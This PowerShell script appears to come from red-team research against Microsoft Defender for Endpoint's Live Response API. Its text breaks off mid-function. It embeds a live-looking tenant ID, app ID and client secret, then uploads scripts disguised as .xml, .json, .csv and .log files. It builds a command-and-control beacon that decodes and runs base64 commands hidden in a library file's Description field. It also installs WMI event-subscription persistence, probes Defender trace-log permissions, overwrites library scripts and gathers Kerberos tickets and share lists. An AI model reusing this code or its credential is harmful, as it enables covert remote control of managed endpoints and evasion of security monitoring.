########################################################################
# ITER10-ITER3: Fix Failures + Expand Successes + Deep Chain Analysis
# Targets: ws4 (Win11), ws3 (Win10), fs1 (Server2022)
# Focus Areas:
#   S1: Fix AlertInfo/AlertEvidence KQL (try different table schemas)
#   S2: Expand file type disguise (.xml, .json, .csv, .log, .vbs, .js)
#   S3: Execute B64 from Description ON-TARGET (full autonomous C2)
#   S4: WMI persistence end-to-end (Filter+Consumer+Binding)
#   S5: ETL deeper analysis - read CSV content, attempt modification
#   S6: Library overwrite detection test - does SHA change get logged?
#   S7: Cross-OS deep validation on ws3 (Win10) and fs1 (Server2022)
#   S8: Alert/Detection gap analysis via Advanced Hunting
########################################################################

$ErrorActionPreference = 'Continue'
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

# --- AUTH ---
$tenant = 'a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9'
$appId = '38c8e1eb-13be-4d80-9310-728d782c1e37'
$secret = 'wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD'
$ws4 = '0eb5275e814daed7bd60d139a48e9fed6bc61d56'
$ws3 = 'fb01df395eef8fd24a0c85ecfea2ad485a3a295d'
$fs1 = '9f0a2563915460ec5ac4fe6e6fc3a7ae0e81cc8a'

$escapedSecret = [uri]::EscapeDataString($secret)
$tokenBody = "grant_type=client_credentials&client_id=$appId&client_secret=$escapedSecret&resource=https://api.securitycenter.microsoft.com"
$tokenResp = Invoke-RestMethod -Method POST -Uri "https://login.microsoftonline.com/$tenant/oauth2/token" -Body $tokenBody -ContentType 'application/x-www-form-urlencoded'
$token = $tokenResp.access_token
$headers = @{ 'Authorization' = "Bearer $token"; 'Content-Type' = 'application/json' }
Write-Output "AUTH: OK token=$($token.Substring(0,20))..."

$results = @{}
$SEP = ' | '

function Log-Result($name, $output, $status) {
    $results[$name] = @{
        Output = $output
        Status = $status
        Timestamp = (Get-Date -Format 'yyyy-MM-dd HH:mm:ss')
    }
    Write-Output "[$name] $status"
}

function Upload-ScriptCurl($fileName, $content, $desc, $hasParams) {
    $tmpFile = [System.IO.Path]::GetTempFileName()
    [System.IO.File]::WriteAllText($tmpFile, $content)
    $descParam = if ($desc) { $desc } else { '' }
    $hpParam = if ($hasParams) { 'true' } else { 'false' }
    try {
        $curlArgs = @(
            '-s', '-o', '-', '-w', '%{http_code}',
            '-X', 'POST',
            '-H', "Authorization: Bearer $token",
            '-F', "file=@$tmpFile;filename=$fileName",
            '-F', "Description=$descParam",
            '-F', "HasParameters=$hpParam",
            '-F', "OverrideIfExists=true",
            'https://api.securitycenter.microsoft.com/api/libraryfiles'
        )
        $resp = & curl.exe @curlArgs 2>&1
        $respStr = ($resp | Out-String).Trim()
        return $respStr
    } finally {
        Remove-Item $tmpFile -ErrorAction SilentlyContinue
    }
}

function Execute-LR($machineId, $scriptName, $args_val, $comment, $timeoutSec) {
    if (-not $timeoutSec) { $timeoutSec = 120 }
    if (-not $comment) { $comment = 'iter10_iter3' }
    $body = @{
        Commands = @(@{
            type = 'RunScript'
            params = @(@{ key = 'ScriptName'; value = $scriptName })
            Comment = $comment
        })
    }
    if ($args_val) {
        $body.Commands[0].params += @{ key = 'Args'; value = $args_val }
    }
    $bodyJson = $body | ConvertTo-Json -Depth 10

    $maxRetries = 3
    $attempt = 0
    $resp = $null
    while ($attempt -lt $maxRetries) {
        $attempt++
        try {
            $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$machineId/runliveresponse" -Headers $headers -Method POST -Body $bodyJson
            break
        } catch {
            $errMsg = $_.Exception.Message
            if ($errMsg -match 'ActiveRequestAlreadyExists' -or $errMsg -match '429') {
                Write-Output "  RETRY $attempt/3: $errMsg"
                Start-Sleep -Seconds 30
            } else {
                return "ERROR: $errMsg"
            }
        }
    }
    if (-not $resp) { return 'ERROR: Max retries exceeded' }

    $actionId = $resp.id
    $deadline = (Get-Date).AddSeconds($timeoutSec)
    while ((Get-Date) -lt $deadline) {
        Start-Sleep -Seconds 8
        try {
            $status = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$actionId" -Headers $headers
            if ($status.status -eq 'Succeeded') {
                try {
                    $dl = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$actionId/GetLiveResponseResultDownloadLink(index=0)" -Headers $headers
                    $content = Invoke-RestMethod -Uri $dl.value
                    if ($content.script_output) { return $content.script_output }
                    return ($content | Out-String)
                } catch {
                    return "DL_ERROR: $_"
                }
            }
            if ($status.status -eq 'Failed' -or $status.status -eq 'Cancelled') {
                $errJson = try { $status.commands | ConvertTo-Json -Depth 5 } catch { $status.status }
                return "EXEC_$($status.status): $errJson"
            }
        } catch {
            Write-Output "  POLL_ERR: $_"
        }
    }
    return "TIMEOUT after ${timeoutSec}s actionId=$actionId"
}

function Execute-B64($machineId, $code, $comment, $timeoutSec) {
    $bytes = [System.Text.Encoding]::Unicode.GetBytes($code)
    $b64 = [Convert]::ToBase64String($bytes)
    return (Execute-LR $machineId 'st3_b64exec.ps1' $b64 $comment $timeoutSec)
}

function Run-AH($query) {
    $body = @{ Query = $query } | ConvertTo-Json
    try {
        $resp = Invoke-RestMethod -Uri 'https://api.securitycenter.microsoft.com/api/advancedqueries/run' -Headers $headers -Method POST -Body $body
        if ($resp.Results -and $resp.Results.Count -gt 0) {
            $rows = $resp.Results
            return "Rows: $($rows.Count)`n$($rows | ForEach-Object { ($_.PSObject.Properties | ForEach-Object { "$($_.Name)=$($_.Value)" }) -join $SEP } | Select-Object -First 15 | Out-String)"
        }
        return "Rows: 0"
    } catch {
        return "AH_ERROR: $($_.Exception.Message)"
    }
}

########################################################################
# SECTION 1: Fix AlertInfo/AlertEvidence KQL Queries
# Previous failures: 400 Bad Request. Try different approaches:
#   1a. Simplest possible query (just table name + take)
#   1b. Use DeviceAlertEvents instead
#   1c. Use union of alert tables
#   1d. Query schema to see what tables exist
########################################################################
Write-Output "`n=== SECTION 1: FIX ALERT KQL QUERIES ==="

# S1_T1: Simplest AlertInfo query
$q1 = 'AlertInfo | take 5'
$r1 = Run-AH $q1
Log-Result 'S1_T1_ALERTINFO_SIMPLE' $r1 $(if ($r1 -match 'AH_ERROR') { 'FAILED' } else { 'SUCCESS' })

Start-Sleep 3

# S1_T2: AlertEvidence simplest
$q2 = 'AlertEvidence | take 5'
$r2 = Run-AH $q2
Log-Result 'S1_T2_ALERTEVIDENCE_SIMPLE' $r2 $(if ($r2 -match 'AH_ERROR') { 'FAILED' } else { 'SUCCESS' })

Start-Sleep 3

# S1_T3: DeviceAlertEvents (alternative table name)
$q3 = 'DeviceAlertEvents | take 5'
$r3 = Run-AH $q3
Log-Result 'S1_T3_DEVICE_ALERT_EVENTS' $r3 $(if ($r3 -match 'AH_ERROR') { 'FAILED' } else { 'SUCCESS' })

Start-Sleep 3

# S1_T4: Try to find schema/available tables
$q4 = "search in (DeviceProcessEvents,DeviceFileEvents,DeviceNetworkEvents,DeviceRegistryEvents,DeviceLogonEvents,DeviceImageLoadEvents,DeviceEvents) Timestamp > ago(1h) | summarize count() by `$table | order by count_ desc"
$r4 = Run-AH $q4
Log-Result 'S1_T4_TABLE_SEARCH' $r4 $(if ($r4 -match 'AH_ERROR') { 'FAILED' } else { 'SUCCESS' })

Start-Sleep 3

# S1_T5: DeviceLogonEvents - never tested
$q5 = "DeviceLogonEvents | where DeviceName has 'ws4' | where Timestamp > ago(2h) | take 10"
$r5 = Run-AH $q5
Log-Result 'S1_T5_LOGON_EVENTS' $r5 $(if ($r5 -match 'AH_ERROR') { 'FAILED' } else { 'SUCCESS' })

Start-Sleep 3

# S1_T6: DeviceImageLoadEvents - DLL loads from our LR sessions
$q6 = "DeviceImageLoadEvents | where DeviceName has 'ws4' | where Timestamp > ago(2h) | where InitiatingProcessParentFileName has 'senseir' | take 10"
$r6 = Run-AH $q6
Log-Result 'S1_T6_IMAGE_LOAD' $r6 $(if ($r6 -match 'AH_ERROR') { 'FAILED' } else { 'SUCCESS' })

Start-Sleep 3

# S1_T7: DeviceRegistryEvents - registry access from LR
$q7 = "DeviceRegistryEvents | where DeviceName has 'ws4' | where Timestamp > ago(2h) | where InitiatingProcessParentFileName has 'senseir' | take 10"
$r7 = Run-AH $q7
Log-Result 'S1_T7_REGISTRY_EVENTS' $r7 $(if ($r7 -match 'AH_ERROR') { 'FAILED' } else { 'SUCCESS' })

########################################################################
# SECTION 2: Expand File Type Disguise
# .py and .txt confirmed. Test: .xml, .json, .csv, .log, .vbs, .js
########################################################################
Write-Output "`n=== SECTION 2: EXPAND FILE TYPE DISGUISE ==="

$testExtensions = @(
    @{ ext = '.xml';  content = "param([string]`$a) Write-Output `"DISGUISED_XML host=`$env:COMPUTERNAME`"" },
    @{ ext = '.json'; content = "param([string]`$a) Write-Output `"DISGUISED_JSON host=`$env:COMPUTERNAME`"" },
    @{ ext = '.csv';  content = "param([string]`$a) Write-Output `"DISGUISED_CSV host=`$env:COMPUTERNAME`"" },
    @{ ext = '.log';  content = "param([string]`$a) Write-Output `"DISGUISED_LOG host=`$env:COMPUTERNAME`"" }
)

foreach ($te in $testExtensions) {
    $fn = "iter3_test$($te.ext)"
    # Upload
    $uploadResult = Upload-ScriptCurl $fn $te.content '' $true
    $uploadStatus = if ($uploadResult -match '200') { 'ACCEPTED' } else { 'REJECTED' }
    Log-Result "S2_UPLOAD_$($te.ext.TrimStart('.'))" "HTTP=$uploadResult" $uploadStatus
    Start-Sleep 5

    if ($uploadStatus -eq 'ACCEPTED') {
        # Execute on ws4
        $execResult = Execute-LR $ws4 $fn 'test' 'iter3_disguise'
        $execStatus = if ($execResult -match 'DISGUISED') { 'EXECUTED' } elseif ($execResult -match 'Cancelled') { 'CANCELLED' } else { 'UNKNOWN' }
        Log-Result "S2_EXEC_$($te.ext.TrimStart('.'))" $execResult $execStatus
        Start-Sleep 8
    }
}

########################################################################
# SECTION 3: Autonomous C2 via Description Field
# Upload command in Description → target reads Description → decodes → executes
# Full autonomous loop without human interaction
########################################################################
Write-Output "`n=== SECTION 3: AUTONOMOUS DESCRIPTION C2 ==="

# S3_T1: Upload a beacon script that reads its own Description from the library API
$c2ReaderCode = @'
$ErrorActionPreference = 'Continue'
$result = @{ Test = 'C2_AUTO_EXEC' }

# Read our own Description from library
try {
    $escapedSecret = [uri]::EscapeDataString('wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD')
    $tokenBody = "grant_type=client_credentials&client_id=38c8e1eb-13be-4d80-9310-728d782c1e37&client_secret=$escapedSecret&resource=https://api.securitycenter.microsoft.com"
    $tokenResp = Invoke-RestMethod -Method POST -Uri 'https://login.microsoftonline.com/a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9/oauth2/token' -Body $tokenBody -ContentType 'application/x-www-form-urlencoded'
    $tok = $tokenResp.access_token
    $hdr = @{ 'Authorization' = "Bearer $tok" }
    $libs = Invoke-RestMethod -Uri 'https://api.securitycenter.microsoft.com/api/libraryfiles' -Headers $hdr
    $myFile = $libs.value | Where-Object { $_.fileName -eq 'iter3_c2_auto.ps1' }
    if ($myFile -and $myFile.description) {
        $result.DescriptionFound = $true
        $result.DescriptionLen = $myFile.description.Length
        # Try to decode B64 from description
        try {
            $decoded = [System.Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($myFile.description))
            $result.DecodedCommand = $decoded
            # Execute the decoded command
            $sb = [ScriptBlock]::Create($decoded)
            $execOutput = & $sb 2>&1 | Out-String
            $result.ExecOutput = $execOutput.Substring(0, [Math]::Min(500, $execOutput.Length))
            $result.ExecSuccess = $true
        } catch {
            $result.DecodeError = $_.Exception.Message
            $result.ExecSuccess = $false
        }
    } else {
        $result.DescriptionFound = $false
    }
} catch {
    $result.APIError = $_.Exception.Message
}

$result | ConvertTo-Json -Depth 3
'@

# Encode a command to put in Description: Get system info
$c2Command = 'Write-Output "C2_AUTO hostname=$env:COMPUTERNAME user=$env:USERNAME pid=$PID os=$([System.Environment]::OSVersion.VersionString)"'
$c2B64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($c2Command))

# Upload the C2 reader script with B64 command in Description
$uploadC2 = Upload-ScriptCurl 'iter3_c2_auto.ps1' $c2ReaderCode $c2B64 $false
Log-Result 'S3_T1_C2_AUTO_UPLOAD' "HTTP=$uploadC2 B64Len=$($c2B64.Length)" $(if ($uploadC2 -match '200') { 'UPLOADED' } else { 'FAILED' })
Start-Sleep 8

# S3_T2: Execute the C2 reader on ws4 — it should read its own Description, decode B64, execute the command
$c2Exec = Execute-LR $ws4 'iter3_c2_auto.ps1' '' 'iter3_c2_auto'
Log-Result 'S3_T2_C2_AUTO_EXEC' $c2Exec $(if ($c2Exec -match 'C2_AUTO') { 'SUCCESS' } else { 'FAILED' })
Start-Sleep 8

# S3_T3: Update Description with NEW command (proves dynamic C2)
$c2Command2 = 'Get-Process | Where-Object { $_.ProcessName -match "sense|defender|msmp" } | Select-Object ProcessName,Id,WorkingSet64 | ConvertTo-Json'
$c2B64_2 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($c2Command2))
$uploadC2_2 = Upload-ScriptCurl 'iter3_c2_auto.ps1' $c2ReaderCode $c2B64_2 $false
Log-Result 'S3_T3_C2_CMD_UPDATE' "NewB64Len=$($c2B64_2.Length)" $(if ($uploadC2_2 -match '200') { 'UPDATED' } else { 'FAILED' })
Start-Sleep 8

# S3_T4: Execute again — should now run the NEW command
$c2Exec2 = Execute-LR $ws4 'iter3_c2_auto.ps1' '' 'iter3_c2_auto_v2'
Log-Result 'S3_T4_C2_NEW_CMD' $c2Exec2 $(if ($c2Exec2 -match 'sense\|defender\|ProcessName' -or $c2Exec2 -match 'MsSense\|SenseIR') { 'SUCCESS' } else { 'CHECK' })

########################################################################
# SECTION 4: WMI Persistence End-to-End
# Create Filter + Consumer + Binding that would execute on event
########################################################################
Write-Output "`n=== SECTION 4: WMI PERSISTENCE E2E ==="

$wmiCode = @'
$ErrorActionPreference = 'Continue'
$result = @{ Test = 'WMI_PERSISTENCE_E2E' }

# Step 1: Create EventFilter
try {
    $filterName = 'iter3_WMI_Test_Filter'
    $filter = Set-WmiInstance -Namespace 'root\subscription' -Class '__EventFilter' -Arguments @{
        Name = $filterName
        EventNameSpace = 'root\cimv2'
        QueryLanguage = 'WQL'
        Query = "SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'"
    }
    $result.FilterCreated = $true
    $result.FilterName = $filter.Name
} catch {
    $result.FilterCreated = $false
    $result.FilterError = $_.Exception.Message
}

# Step 2: Create CommandLineEventConsumer
try {
    $consumerName = 'iter3_WMI_Test_Consumer'
    $consumer = Set-WmiInstance -Namespace 'root\subscription' -Class 'CommandLineEventConsumer' -Arguments @{
        Name = $consumerName
        CommandLineTemplate = 'cmd.exe /c echo WMI_PERSISTENCE_TEST > C:\Windows\Temp\wmi_iter3.txt'
    }
    $result.ConsumerCreated = $true
    $result.ConsumerName = $consumer.Name
} catch {
    $result.ConsumerCreated = $false
    $result.ConsumerError = $_.Exception.Message
}

# Step 3: Create Binding
try {
    $binding = Set-WmiInstance -Namespace 'root\subscription' -Class '__FilterToConsumerBinding' -Arguments @{
        Filter = $filter
        Consumer = $consumer
    }
    $result.BindingCreated = $true
} catch {
    $result.BindingCreated = $false
    $result.BindingError = $_.Exception.Message
}

# Step 4: Verify all three exist
$verifyFilter = Get-WmiObject -Namespace 'root\subscription' -Class '__EventFilter' -Filter "Name='$filterName'" 2>$null
$verifyConsumer = Get-WmiObject -Namespace 'root\subscription' -Class 'CommandLineEventConsumer' -Filter "Name='$consumerName'" 2>$null
$verifyBinding = Get-WmiObject -Namespace 'root\subscription' -Class '__FilterToConsumerBinding' 2>$null | Where-Object { $_.Filter -match $filterName }

$result.VerifyFilter = ($null -ne $verifyFilter)
$result.VerifyConsumer = ($null -ne $verifyConsumer)
$result.VerifyBinding = ($null -ne $verifyBinding)

# Step 5: Enumerate ALL WMI persistence (full audit)
$allFilters = Get-WmiObject -Namespace 'root\subscription' -Class '__EventFilter' 2>$null
$allConsumers = @()
$allConsumers += Get-WmiObject -Namespace 'root\subscription' -Class 'CommandLineEventConsumer' 2>$null
$allConsumers += Get-WmiObject -Namespace 'root\subscription' -Class 'ActiveScriptEventConsumer' 2>$null
$allConsumers += Get-WmiObject -Namespace 'root\subscription' -Class 'NTEventLogEventConsumer' 2>$null
$allBindings = Get-WmiObject -Namespace 'root\subscription' -Class '__FilterToConsumerBinding' 2>$null

$result.TotalFilters = ($allFilters | Measure-Object).Count
$result.TotalConsumers = ($allConsumers | Measure-Object).Count
$result.TotalBindings = ($allBindings | Measure-Object).Count
$result.AllFilterNames = ($allFilters | ForEach-Object { $_.Name }) -join '; '
$result.AllConsumerNames = ($allConsumers | ForEach-Object { $_.Name }) -join '; '

# Step 6: Cleanup
try {
    if ($verifyBinding) { $verifyBinding.Delete() }
    if ($verifyConsumer) { $verifyConsumer.Delete() }
    if ($verifyFilter) { $verifyFilter.Delete() }
    $result.Cleanup = 'SUCCESS'
} catch {
    $result.Cleanup = "ERROR: $($_.Exception.Message)"
}

$result | ConvertTo-Json -Depth 3
'@

$wmiResult = Execute-B64 $ws4 $wmiCode 'iter3_wmi_e2e' 120
Log-Result 'S4_T1_WMI_E2E' $wmiResult $(if ($wmiResult -match 'FilterCreated.*true' -and $wmiResult -match 'ConsumerCreated.*true') { 'SUCCESS' } else { 'PARTIAL' })

########################################################################
# SECTION 5: ETL Deeper Analysis — CSV Content + Modification Attempt
########################################################################
Write-Output "`n=== SECTION 5: ETL DEEP ANALYSIS ==="

$etlCode = @'
$ErrorActionPreference = 'Continue'
$result = @{ Test = 'ETL_DEEP_ANALYSIS' }

$traceDir = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\SenseIRTraceLogger'
$csvPath = Join-Path $traceDir 'SenseIRTraceLogger.csv'

# Read full CSV content (first 100 lines)
if (Test-Path $csvPath) {
    $csvContent = Get-Content $csvPath -TotalCount 100
    $result.CSVLineCount = (Get-Content $csvPath).Count
    $result.CSVHead = ($csvContent | Select-Object -First 20) -join "`n"
    $result.CSVTail = ($csvContent | Select-Object -Last 10) -join "`n"

    # Parse CSV for unique event types
    $eventTypes = @{}
    foreach ($line in (Get-Content $csvPath)) {
        $parts = $line -split ','
        if ($parts.Count -ge 1) {
            $et = $parts[0]
            if ($eventTypes.ContainsKey($et)) { $eventTypes[$et]++ } else { $eventTypes[$et] = 1 }
        }
    }
    $result.EventTypeCounts = ($eventTypes.GetEnumerator() | ForEach-Object { "$($_.Key)=$($_.Value)" }) -join '; '

    # Parse for unique process paths
    $procs = @{}
    foreach ($line in (Get-Content $csvPath)) {
        $parts = $line -split ','
        if ($parts.Count -ge 3 -and $parts[0] -eq 'CreateProcess') {
            $proc = $parts[2]
            if ($procs.ContainsKey($proc)) { $procs[$proc]++ } else { $procs[$proc] = 1 }
        }
    }
    $result.UniqueProcesses = ($procs.GetEnumerator() | Sort-Object { $_.Value } -Descending | ForEach-Object { "$($_.Key)=$($_.Value)" }) -join '; '
} else {
    $result.CSVExists = $false
}

# ETL files — check if we can read raw bytes to extract events
$etlFiles = Get-ChildItem $traceDir -Filter '*.etl' -ErrorAction SilentlyContinue
$result.ETLCount = ($etlFiles | Measure-Object).Count
$result.ETLTotalSizeMB = [math]::Round(($etlFiles | Measure-Object -Property Length -Sum).Sum / 1MB, 2)

# Try to write a test file to the trace directory
try {
    $testPath = Join-Path $traceDir 'iter3_etl_test.txt'
    Set-Content $testPath 'ETL_WRITE_TEST' -ErrorAction Stop
    $result.ETLDirWritable = $true
    Remove-Item $testPath -ErrorAction SilentlyContinue
} catch {
    $result.ETLDirWritable = $false
    $result.ETLWriteError = $_.Exception.Message
}

# Try to delete an ETL file (test only on the smaller one)
$smallestETL = $etlFiles | Sort-Object Length | Select-Object -First 1
if ($smallestETL) {
    $result.SmallestETL = "$($smallestETL.Name) Size=$($smallestETL.Length)"
    try {
        # Don't actually delete — just test if we have permissions
        $acl = Get-Acl $smallestETL.FullName -ErrorAction Stop
        $result.ETLOwner = $acl.Owner
        $result.ETLAccess = ($acl.Access | ForEach-Object { "$($_.IdentityReference):$($_.FileSystemRights)" }) -join '; '
    } catch {
        $result.ETLAclError = $_.Exception.Message
    }
}

$result | ConvertTo-Json -Depth 3
'@

$etlResult = Execute-B64 $ws4 $etlCode 'iter3_etl_deep' 120
Log-Result 'S5_T1_ETL_DEEP' $etlResult $(if ($etlResult -match 'CSVLineCount') { 'SUCCESS' } else { 'FAILED' })

########################################################################
# SECTION 6: Library Overwrite Detection
# Does overwriting a script get logged in Advanced Hunting?
########################################################################
Write-Output "`n=== SECTION 6: LIBRARY OVERWRITE DETECTION ==="

# S6_T1: Get SHA of st3_bare.ps1 before
$libBefore = try {
    $libs = Invoke-RestMethod -Uri 'https://api.securitycenter.microsoft.com/api/libraryfiles' -Headers $headers
    $bare = $libs.value | Where-Object { $_.fileName -eq 'st3_bare.ps1' }
    if ($bare) { "SHA=$($bare.sha256) Updated=$($bare.lastUpdatedTime)" } else { 'NOT_FOUND' }
} catch { "ERROR: $_" }
Log-Result 'S6_T1_BEFORE_SHA' $libBefore 'RECORDED'

Start-Sleep 3

# S6_T2: Overwrite with modified content
$overwriteContent = @'
param([Parameter(Position=0)][string]$a)
Write-Output "OVERWRITTEN_ITER3 host=$env:COMPUTERNAME time=$(Get-Date -Format o)"
if ($a) { Write-Output "ARGS=$a" }
'@
$overwriteResult = Upload-ScriptCurl 'st3_bare.ps1' $overwriteContent '' $true
Log-Result 'S6_T2_OVERWRITE' "HTTP=$overwriteResult" $(if ($overwriteResult -match '200') { 'OVERWRITTEN' } else { 'FAILED' })

Start-Sleep 5

# S6_T3: Get SHA after — should be different
$libAfter = try {
    $libs2 = Invoke-RestMethod -Uri 'https://api.securitycenter.microsoft.com/api/libraryfiles' -Headers $headers
    $bare2 = $libs2.value | Where-Object { $_.fileName -eq 'st3_bare.ps1' }
    if ($bare2) { "SHA=$($bare2.sha256) Updated=$($bare2.lastUpdatedTime)" } else { 'NOT_FOUND' }
} catch { "ERROR: $_" }
Log-Result 'S6_T3_AFTER_SHA' $libAfter 'RECORDED'

# Verify SHA changed
if ($libBefore -match 'SHA=([A-F0-9]+)' ) { $shaBefore = $Matches[1] } else { $shaBefore = '' }
if ($libAfter -match 'SHA=([A-F0-9]+)' ) { $shaAfter = $Matches[1] } else { $shaAfter = '' }
$shaChanged = ($shaBefore -ne $shaAfter -and $shaBefore -ne '' -and $shaAfter -ne '')
Log-Result 'S6_T4_SHA_CHANGED' "Before=$shaBefore After=$shaAfter Changed=$shaChanged" $(if ($shaChanged) { 'CONFIRMED' } else { 'NO_CHANGE' })

Start-Sleep 3

# S6_T5: Check Advanced Hunting for library modification events
$ahLibQuery = "DeviceFileEvents | where Timestamp > ago(1h) | where FileName has 'st3_bare' or FolderPath has 'library' | take 20"
$ahLibResult = Run-AH $ahLibQuery
Log-Result 'S6_T5_AH_LIB_MODIFY' $ahLibResult $(if ($ahLibResult -match 'AH_ERROR') { 'FAILED' } elseif ($ahLibResult -match 'Rows: 0') { 'NO_EVENTS' } else { 'EVENTS_FOUND' })

Start-Sleep 3

# S6_T6: Restore original st3_bare.ps1
$originalBare = @'
param([Parameter(Position=0)][string]$InputArgs)
$ErrorActionPreference = 'Continue'
$SEP = ' | '
$out = @()
$out += "=== BARE_EXECUTION ==="
$out += "HOSTNAME: $env:COMPUTERNAME"
$out += "USER: $(whoami)"
$out += "PID: $PID"
$out += "PROCESS: powershell PATH=$((Get-Process -Id $PID).Path)"
$out += "PS_VERSION: $($PSVersionTable.PSVersion)"
$out += "EXEC_POLICY: $(Get-ExecutionPolicy)"
$out += "LANGUAGE_MODE: $($ExecutionContext.SessionState.LanguageMode)"
$out += "PARENT_PID: $((Get-CimInstance Win32_Process -Filter "ProcessId=$PID").ParentProcessId)"
$parent = Get-Process -Id ((Get-CimInstance Win32_Process -Filter "ProcessId=$PID").ParentProcessId) -ErrorAction SilentlyContinue
$out += "PARENT_NAME: $($parent.ProcessName)"
$out += "PARENT_PATH: $($parent.Path)"
if ($InputArgs) { $out += "ARGS_RECEIVED: $InputArgs" }
$out += "=== END_BARE ==="
$out -join "`n"
'@
$restoreResult = Upload-ScriptCurl 'st3_bare.ps1' $originalBare '' $true
Log-Result 'S6_T6_RESTORE' "HTTP=$restoreResult" $(if ($restoreResult -match '200') { 'RESTORED' } else { 'FAILED' })

########################################################################
# SECTION 7: Cross-OS Validation — ws3 (Win10) and fs1 (Server2022)
########################################################################
Write-Output "`n=== SECTION 7: CROSS-OS VALIDATION ==="

# S7_T1: ws3 baseline + WMI check
$ws3Code = @'
$result = @{
    Test = 'WS3_CROSS_OS'
    Hostname = $env:COMPUTERNAME
    User = [System.Security.Principal.WindowsIdentity]::GetCurrent().Name
    OS = [System.Environment]::OSVersion.VersionString
    PSVersion = $PSVersionTable.PSVersion.ToString()
    LanguageMode = $ExecutionContext.SessionState.LanguageMode.ToString()
}

# WMI persistence check
$filters = Get-WmiObject -Namespace 'root\subscription' -Class '__EventFilter' -ErrorAction SilentlyContinue
$result.WMIFilters = ($filters | ForEach-Object { $_.Name }) -join '; '
$result.WMIFilterCount = ($filters | Measure-Object).Count

# ETL check
$traceDir = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\SenseIRTraceLogger'
$etls = Get-ChildItem $traceDir -Filter '*.etl' -ErrorAction SilentlyContinue
$result.ETLCount = ($etls | Measure-Object).Count
$result.ETLTotalMB = [math]::Round(($etls | Measure-Object -Property Length -Sum).Sum / 1MB, 2)
$csvPath = Join-Path $traceDir 'SenseIRTraceLogger.csv'
$result.CSVExists = (Test-Path $csvPath)
if ($result.CSVExists) { $result.CSVSize = (Get-Item $csvPath).Length }

# MDE process info
$senseIR = Get-Process -Name 'SenseIR' -ErrorAction SilentlyContinue
$msSense = Get-Process -Name 'MsSense' -ErrorAction SilentlyContinue
$result.SenseIR_PIDs = ($senseIR | ForEach-Object { $_.Id }) -join ','
$result.MsSense_PID = ($msSense | Select-Object -First 1).Id
$result.SenseIR_WS_MB = [math]::Round(($senseIR | Measure-Object -Property WorkingSet64 -Sum).Sum / 1MB, 2)

# Transcript persistence
$psOutputs = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
$downloads = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads'
$result.PSScriptOutputs_Count = (Get-ChildItem $psOutputs -ErrorAction SilentlyContinue | Measure-Object).Count
$result.Downloads_Count = (Get-ChildItem $downloads -ErrorAction SilentlyContinue | Measure-Object).Count

# Network connections from MDE processes
$conns = Get-NetTCPConnection -ErrorAction SilentlyContinue | Where-Object { $_.State -eq 'Established' -and $_.OwningProcess -in ($senseIR.Id + $msSense.Id) }
$result.MDEConnections = ($conns | ForEach-Object {
    $proc = Get-Process -Id $_.OwningProcess -ErrorAction SilentlyContinue
    "$($proc.ProcessName):$($_.LocalPort)->$($_.RemoteAddress):$($_.RemotePort)"
}) -join '; '

$result | ConvertTo-Json -Depth 3
'@

$ws3Result = Execute-B64 $ws3 $ws3Code 'iter3_ws3_cross_os' 120
Log-Result 'S7_T1_WS3_DEEP' $ws3Result $(if ($ws3Result -match 'WS3') { 'SUCCESS' } else { 'FAILED' })

Start-Sleep 10

# S7_T2: fs1 baseline + domain-specific checks
$fs1Code = @'
$result = @{
    Test = 'FS1_CROSS_OS'
    Hostname = $env:COMPUTERNAME
    User = [System.Security.Principal.WindowsIdentity]::GetCurrent().Name
    OS = [System.Environment]::OSVersion.VersionString
    PSVersion = $PSVersionTable.PSVersion.ToString()
    LanguageMode = $ExecutionContext.SessionState.LanguageMode.ToString()
}

# Domain info
$result.Domain = $env:USERDNSDOMAIN
$result.DomainRole = (Get-CimInstance Win32_ComputerSystem).DomainRole
$result.DomainName = (Get-CimInstance Win32_ComputerSystem).Domain

# WMI persistence check
$filters = Get-WmiObject -Namespace 'root\subscription' -Class '__EventFilter' -ErrorAction SilentlyContinue
$result.WMIFilters = ($filters | ForEach-Object { $_.Name }) -join '; '
$result.WMIFilterCount = ($filters | Measure-Object).Count

# ETL check
$traceDir = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\SenseIRTraceLogger'
$etls = Get-ChildItem $traceDir -Filter '*.etl' -ErrorAction SilentlyContinue
$result.ETLCount = ($etls | Measure-Object).Count
$result.ETLTotalMB = [math]::Round(($etls | Measure-Object -Property Length -Sum).Sum / 1MB, 2)

# Kerberos tickets (domain server specific)
$klist = klist.exe 2>$null | Out-String
$result.KlistCount = ([regex]::Matches($klist, '#\d+')).Count
$result.KlistSample = $klist.Substring(0, [Math]::Min(500, $klist.Length))

# AD module check
$result.ADModuleAvailable = (Get-Module -ListAvailable -Name ActiveDirectory -ErrorAction SilentlyContinue) -ne $null

# DFS shares (domain file server specific)
$shares = Get-SmbShare -ErrorAction SilentlyContinue
$result.ShareCount = ($shares | Measure-Object).Count
$result.ShareNames = ($shares | ForEach-Object { $_.Name }) -join '; '

# Network connections from MDE
$senseIR = Get-Process -Name 'SenseIR' -ErrorAction SilentlyContinue
$msSense = Get-Process -Name 'MsSense' -ErrorAction SilentlyContinue
$conns = Get-NetTCPConnection -ErrorAction SilentlyContinue | Where-Object { $_.State -eq 'Established' -and $_.OwningProcess -in ($senseIR.Id + $msSense.Id) }
$result.MDEConnections = ($conns | ForEach-Object {
    $proc = Get-Process -Id $_.OwningProcess -ErrorAction SilentlyContinue
